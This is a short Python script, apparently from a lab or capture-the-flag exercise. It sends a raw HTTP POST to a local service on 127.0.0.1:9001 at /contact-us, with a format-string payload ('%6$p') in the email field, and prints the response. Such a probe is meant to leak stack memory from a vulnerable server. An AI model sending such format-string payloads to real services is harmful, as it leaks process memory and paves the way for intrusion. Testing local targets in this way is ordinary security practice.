import socket
body=b'email=X%6$pY'
req=b'POST /contact-us HTTP/1.1\r\nHost: x\r\nContent-Length: %d\r\n\r\n%s'%(len(body),body)
s=socket.create_connection(('127.0.0.1',9001),timeout=5)
s.sendall(req)
print(repr(s.recv(4096)))
s.close()
